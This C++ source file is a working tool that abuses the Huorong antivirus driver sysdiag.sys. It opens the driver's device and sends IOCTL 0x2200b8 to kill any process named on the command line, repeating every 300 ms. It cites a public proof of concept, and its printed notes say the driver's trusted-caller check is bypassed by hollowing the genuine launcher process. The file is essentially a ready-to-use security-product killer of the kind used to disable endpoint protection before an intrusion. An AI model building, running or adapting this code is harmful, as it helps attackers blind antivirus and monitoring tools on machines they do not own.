#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdint>
#include <cstdio>

namespace {
    // HUORONG_TERMINATE_PROCESS (Huorong 6.0, sysdiag.sys).
    // Verified against: https://gist.github.com/xusheng6/8b53a102d81b22d53e0c47c03a3a5cda
    constexpr DWORD IOCTL_KILL_PROCESS = 0x2200b8;
    constexpr const wchar_t* DRIVER_PATH = L"\\\\.\\SysDiag::IOKit";
    constexpr const wchar_t* DRIVER_PATH_ACTMON = L"\\\\.\\HR::ActMon";
    constexpr DWORD DEVICE_ACCESS = 0x10000000; // GENERIC_ALL, as used by the PoC

    // terminate_request per the PoC: 16 bytes { uint64 process_id; uint64 status; }.
    // The PoC passes the SAME 16-byte buffer as the output buffer.
    struct TerminateRequest {
        uint64_t processId;
        uint64_t status;
    };

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;


    HANDLE hDevice = CreateFileW(DRIVER_PATH, DEVICE_ACCESS,
                                  FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                                  OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE) {
        // actmon build instead opens \\.\HR::ActMon
        hDevice = CreateFileW(DRIVER_PATH_ACTMON, DEVICE_ACCESS,
                               FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    }
    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open driver handle (SysDiag::IOKit and HR::ActMon). Error: %lu\n", GetLastError());
        return;
    }
    printf("[+] Connected to driver. Monitoring for processes...\n");

    DWORD bytesReturned;

    while (true) {
        bytesReturned = 0;
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            printf("[*] Sending IOCTL 0x2200b8 to terminate PID %lu...\n", pid);

            TerminateRequest request{};
            request.processId = static_cast<uint64_t>(pid);
            request.status = 0;

            BOOL success = DeviceIoControl(hDevice, IOCTL_KILL_PROCESS,
                                           &request, sizeof(request),
                                           &request, sizeof(request),
                                           &bytesReturned, nullptr);

            if (!success) {
                printf("[-] DeviceIoControl failed for PID %lu. Error: %lu\n", pid, GetLastError());
            } else {
                printf("[+] Success! IOCTL sent for PID %lu. status=0x%llx\n",
                       pid, static_cast<unsigned long long>(request.status));
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    printf("[*] BYOTC note: sysdiag.sys enforces a trusted-caller check.\n");
    printf("[*] It must be loaded by the genuine Huorong client (SysDiag.exe / actmon launcher);\n");
    printf("[*] the PoC hollows the real launcher so the driver loads under it.\n");

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
